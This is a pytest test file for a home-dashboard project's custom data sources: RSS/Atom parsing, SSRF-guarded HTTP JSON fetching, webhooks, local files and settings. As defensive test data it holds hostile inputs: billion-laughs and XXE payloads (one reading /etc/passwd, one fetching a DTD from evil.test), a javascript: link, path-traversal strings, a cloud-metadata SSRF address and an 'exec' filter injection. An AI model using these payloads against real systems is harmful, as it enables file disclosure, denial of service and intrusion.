"""Custom sources: RSS/Atom parsing (including hostile XML), HTTP JSON through the
SSRF guard, webhooks (auth, limits, events), local files (no traversal), settings."""

from __future__ import annotations

import json
from collections.abc import Awaitable, Callable, Sequence
from datetime import UTC, datetime
from pathlib import Path

import httpx
import pytest
from pydantic import ValidationError

from pixelhub.integrations.custom.files import LocalFile, UnsafePathError, read_source, safe_path
from pixelhub.integrations.custom.http import HttpJson, resolve_headers
from pixelhub.integrations.custom.rss import FeedError, RssFeed, parse_feed, parse_xml, plain
from pixelhub.integrations.custom.webhooks import (
    BURST,
    MAX_BODY,
    Outcome,
    WebhookStore,
    new_token,
    parse_body,
)
from pixelhub.integrations.settings import (
    BrokerSettings,
    CustomSources,
    FileSource,
    Header,
    HomeAssistantSettings,
    HttpSource,
    MqttSettings,
    RssSource,
    WebhookSource,
)
from pixelhub.providers.netguard import BlockedURLError

NOW = datetime(2026, 11, 29, 12, 0, tzinfo=UTC)


def resolver_for(address: str) -> Callable[[str, int], Awaitable[Sequence[str]]]:
    async def resolve(_host: str, _port: int) -> Sequence[str]:
        return [address]

    return resolve


# -- RSS / Atom ----------------------------------------------------------------------------

RSS = b"""<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0" xmlns:dc="http://purl.org/dc/elements/1.1/"><channel>
<title>Example &amp; News</title>
<item><title>First <b>story</b></title><link>https://example.com/1</link>
<pubDate>Sun, 29 Nov 2026 10:00:00 GMT</pubDate>
<description>&lt;p&gt;Hello&lt;/p&gt;</description></item>
<item><title><![CDATA[Second: caf\xc3\xa9]]></title><link>javascript:alert(1)</link></item>
<item><title></title></item>
</channel></rss>"""

ATOM = b"""<?xml version="1.0" encoding="utf-8"?>
<feed xmlns="http://www.w3.org/2005/Atom"><title>Atom feed</title>
<entry><title>An entry</title><link rel="alternate" href="https://example.org/a"/>
<updated>2026-11-29T09:30:00Z</updated><summary>Short</summary></entry>
</feed>"""

RDF = b"""<?xml version="1.0"?>
<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#" xmlns="http://purl.org/rss/1.0/">
<channel><title>RDF</title></channel><item><title>Old style</title><link>https://x.org/</link></item>
</rdf:RDF>"""


def test_rss_atom_and_rdf_parse() -> None:
    rss = parse_feed(RSS)
    assert rss["title"] == "Example & News"
    assert rss["items"] == [
        {
            "title": "First story",
            "link": "https://example.com/1",
            "published": "2026-11-29T10:00:00+00:00",
            "summary": "Hello",
        },
        {"title": "Second: café", "link": "", "published": None, "summary": ""},
    ]
    atom = parse_feed(ATOM)
    assert atom["title"] == "Atom feed"
    assert atom["items"] == [
        {
            "title": "An entry",
            "link": "https://example.org/a",
            "published": "2026-11-29T09:30:00+00:00",
            "summary": "Short",
        }
    ]
    assert parse_feed(RDF)["items"][0]["title"] == "Old style"  # type: ignore[index,call-overload]
    assert len(parse_feed(RSS, max_items=1)["items"]) == 1  # type: ignore[arg-type]


@pytest.mark.parametrize(
    "document",
    [
        # Billion laughs.
        b"""<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">
        <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]>
        <rss><channel><title>&lol2;</title></channel></rss>""",
        # External entity (XXE).
        b"""<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
        <rss><channel><title>&x;</title></channel></rss>""",
        # Parameter entity pulling an external DTD.
        b"""<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://evil.test/x.dtd"> %p;]>
        <rss><channel/></rss>""",
        # Unparsed entity.
        b"""<?xml version="1.0"?>
        <!DOCTYPE r [<!NOTATION n SYSTEM "x"><!ENTITY u SYSTEM "y" NDATA n>]>
        <rss/>""",
    ],
)
def test_hostile_xml_is_refused(document: bytes) -> None:
    with pytest.raises(FeedError):
        parse_feed(document)


def test_malformed_deep_and_foreign_documents() -> None:
    with pytest.raises(FeedError, match="well-formed"):
        parse_xml(b"<rss><channel>")
    with pytest.raises(FeedError, match="nested too deeply"):
        parse_xml(b"<a>" * 40 + b"</a>" * 40)
    with pytest.raises(FeedError, match="not an RSS or Atom"):
        parse_feed(b"<html><body/></html>")
    with pytest.raises(FeedError, match="larger than"):
        parse_xml(b"<a>" + b"x" * 1_000_001 + b"</a>")
    assert plain("<b>Bold</b> &amp;\n  more", 80) == "Bold & more"
    assert plain("x" * 50, 10) == "xxxxxxxxx…"


async def test_rss_provider_fetches_through_the_guard() -> None:
    seen: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        return httpx.Response(200, content=RSS, headers={"content-type": "application/rss+xml"})

    source = RssSource(id="news", name="News", url="https://news.example/feed")
    feed = RssFeed(source, transport=httpx.MockTransport(handler), resolver=resolver_for("8.8.8.8"))
    value = await feed.fetch(httpx.AsyncClient())
    assert value["title"] == "Example & News"  # type: ignore[index,call-overload]
    assert seen[0].url.host == "8.8.8.8"  # pinned to the validated address
    assert seen[0].headers["host"] == "news.example"
    assert "news.example" not in str(feed.key)  # the URL is hashed in status keys

    def html(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, content=b"<html/>", headers={"content-type": "text/html"})

    wrong = RssFeed(source, transport=httpx.MockTransport(html), resolver=resolver_for("8.8.8.8"))
    with pytest.raises(FeedError, match="content type"):
        await wrong.fetch(httpx.AsyncClient())


# -- HTTP JSON -----------------------------------------------------------------------------


async def test_http_json_headers_secrets_and_ssrf() -> None:
    seen: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        return httpx.Response(200, json={"power": 1234})

    source = HttpSource(
        id="inverter",
        name="Inverter",
        url="https://api.example/v1?key=SECRET",
        headers=(
            Header(name="Authorization", secret="inverter.token", prefix="Bearer "),
            Header(name="X-Plain", value="1"),
            Header(name="X-Missing", secret="not.stored"),
        ),
    )
    headers = resolve_headers(source, {"inverter.token": "abc"}.get)
    assert headers == {"Authorization": "Bearer abc", "X-Plain": "1"}
    provider = HttpJson(
        source, headers, transport=httpx.MockTransport(handler), resolver=resolver_for("8.8.4.4")
    )
    assert await provider.fetch(httpx.AsyncClient()) == {"power": 1234}
    assert seen[0].headers["authorization"] == "Bearer abc"
    assert "SECRET" not in str(provider.key)
    assert "abc" not in str(provider.key)
    assert provider.source == "api.example"

    private = HttpJson(
        source, {}, transport=httpx.MockTransport(handler), resolver=resolver_for("192.168.1.5")
    )
    with pytest.raises(BlockedURLError, match="not a public address"):
        await private.fetch(httpx.AsyncClient())
    lan = HttpJson(
        source.model_copy(update={"allow_private": True}),
        {},
        transport=httpx.MockTransport(handler),
        resolver=resolver_for("192.168.1.5"),
    )
    assert await lan.fetch(httpx.AsyncClient()) == {"power": 1234}
    metadata = HttpJson(
        source.model_copy(update={"allow_private": True}),
        {},
        transport=httpx.MockTransport(handler),
        resolver=resolver_for("169.254.169.254"),
    )
    with pytest.raises(BlockedURLError, match="never allowed"):
        await metadata.fetch(httpx.AsyncClient())


async def test_http_json_size_and_content_type_caps() -> None:
    def big(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(
            200,
            content=b"[" + b"1," * 200_000 + b"1]",
            headers={"content-type": "application/json"},
        )

    def text(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, content=b"hi", headers={"content-type": "text/html"})

    source = HttpSource(id="x", name="X", url="https://api.example/")
    for handler, error in ((big, "limit is 256000"), (text, "content type")):
        provider = HttpJson(
            source, {}, transport=httpx.MockTransport(handler), resolver=resolver_for("8.8.8.8")
        )
        with pytest.raises(Exception, match=error):
            await provider.fetch(httpx.AsyncClient())


# -- webhooks ------------------------------------------------------------------------------


def hook(token_hash: str, **extra: object) -> WebhookSource:
    return WebhookSource.model_validate(
        {"id": "door", "name": "Door", "token_hash": token_hash, **extra}
    )


def test_webhook_auth_limits_and_listeners() -> None:
    token, digest = new_token()
    store = WebhookStore(lambda: NOW)
    store.configure([hook(digest)])
    seen: list[object] = []
    remove = store.listen("door", lambda d: seen.append(d.value))
    body = json.dumps({"open": True}).encode()
    assert store.deliver("nope", token, body, "application/json") is Outcome.UNKNOWN
    assert store.deliver("door", None, body, "application/json") is Outcome.FORBIDDEN
    assert store.deliver("door", "wrong", body, "application/json") is Outcome.FORBIDDEN
    assert store.deliver("door", token, b"x" * (MAX_BODY + 1), "text/plain") is Outcome.TOO_LARGE
    assert store.deliver("door", token, b"\xff", "text/plain") is Outcome.INVALID
    assert store.deliver("door", token, b"{", "application/json") is Outcome.INVALID
    assert store.deliver("door", token, b"<x/>", "application/xml") is Outcome.INVALID
    assert store.deliver("door", token, body, "application/json; charset=utf-8") is Outcome.ACCEPTED
    assert seen == [{"open": True}]
    latest = store.latest("door")
    assert latest is not None
    assert latest.received_at == NOW
    outcomes = [store.deliver("door", token, b"ok", "text/plain") for _ in range(BURST)]
    assert Outcome.RATE_LIMITED in outcomes
    assert store.retry_after("door") > 0
    remove()
    late: list[object] = []
    store.listen("door", lambda d: late.append(d.value))
    assert late == ["ok"]  # the latest delivery is replayed
    store.configure([])
    assert store.latest("door") is None


def test_parse_body() -> None:
    assert parse_body(b'{"a": 1}', "application/json") == {"a": 1}
    assert parse_body(b'{"a": 1}', "application/vnd.x+json") == {"a": 1}
    assert parse_body(b"hello", "text/plain; charset=utf-8") == "hello"
    assert parse_body(b"hello", "") is None
    assert parse_body(b"[" * 100_000, "application/json") is None


# -- files ---------------------------------------------------------------------------------


async def test_files_stay_inside_the_sources_folder(tmp_path: Path) -> None:
    base = tmp_path / "sources"
    (base / "sub").mkdir(parents=True)
    (base / "sub" / "power.json").write_text('{"w": 5}', encoding="utf-8")
    (base / "note.txt").write_text("hello", encoding="utf-8")
    (tmp_path / "secret.txt").write_text("no", encoding="utf-8")
    (base / "link.txt").symlink_to(tmp_path / "secret.txt")
    assert read_source(base, "sub/power.json", "json") == {"w": 5}
    assert read_source(base, "note.txt", "text") == "hello"
    with pytest.raises(UnsafePathError):
        safe_path(base, "../secret.txt")
    with pytest.raises(UnsafePathError):
        read_source(base, "link.txt", "text")
    provider = LocalFile(FileSource(id="p", name="P", path="sub/power.json"), base)
    assert await provider.fetch(httpx.AsyncClient()) == {"w": 5}
    for bad in ("../x", "/etc/passwd", "a/../../b", "a\\b", "", "./a"):
        with pytest.raises(ValidationError):
            FileSource(id="p", name="P", path=bad)


# -- settings ------------------------------------------------------------------------------


def test_settings_validation() -> None:
    with pytest.raises(ValidationError, match="localhost"):
        BrokerSettings(host="0.0.0.0", allow_anonymous=True)  # noqa: S104
    assert BrokerSettings(host="::1", allow_anonymous=True).allow_anonymous
    with pytest.raises(ValidationError, match="host"):
        MqttSettings(enabled=True)
    with pytest.raises(ValidationError, match="bundled broker on"):
        MqttSettings(enabled=True, use_bundled_broker=True)
    with pytest.raises(ValidationError, match="state publishing"):
        MqttSettings(accept_commands=True)
    with pytest.raises(ValidationError):
        MqttSettings(base_topic="a/+")
    with pytest.raises(ValidationError):
        MqttSettings(base_topic="/lead")
    assert MqttSettings(publish_state=True).state_prefix == "pixelhub/main"
    with pytest.raises(ValidationError, match="URL"):
        HomeAssistantSettings(url="ftp://x")
    assert HomeAssistantSettings(url="http://ha.local:8123/").url == "http://ha.local:8123"
    with pytest.raises(ValidationError, match="cannot be set"):
        Header(name="Cookie", value="x")
    with pytest.raises(ValidationError, match="unique"):
        CustomSources(
            sources=(
                WebhookSource(id="a", name="A"),
                WebhookSource(id="a", name="B"),
            )
        )
    with pytest.raises(ValidationError):
        HttpSource(id="x", name="X", url="https://x.org", interval_s=5)
    with pytest.raises(ValidationError, match="unknown filter"):
        WebhookSource(id="a", name="A", event_title="x | exec")
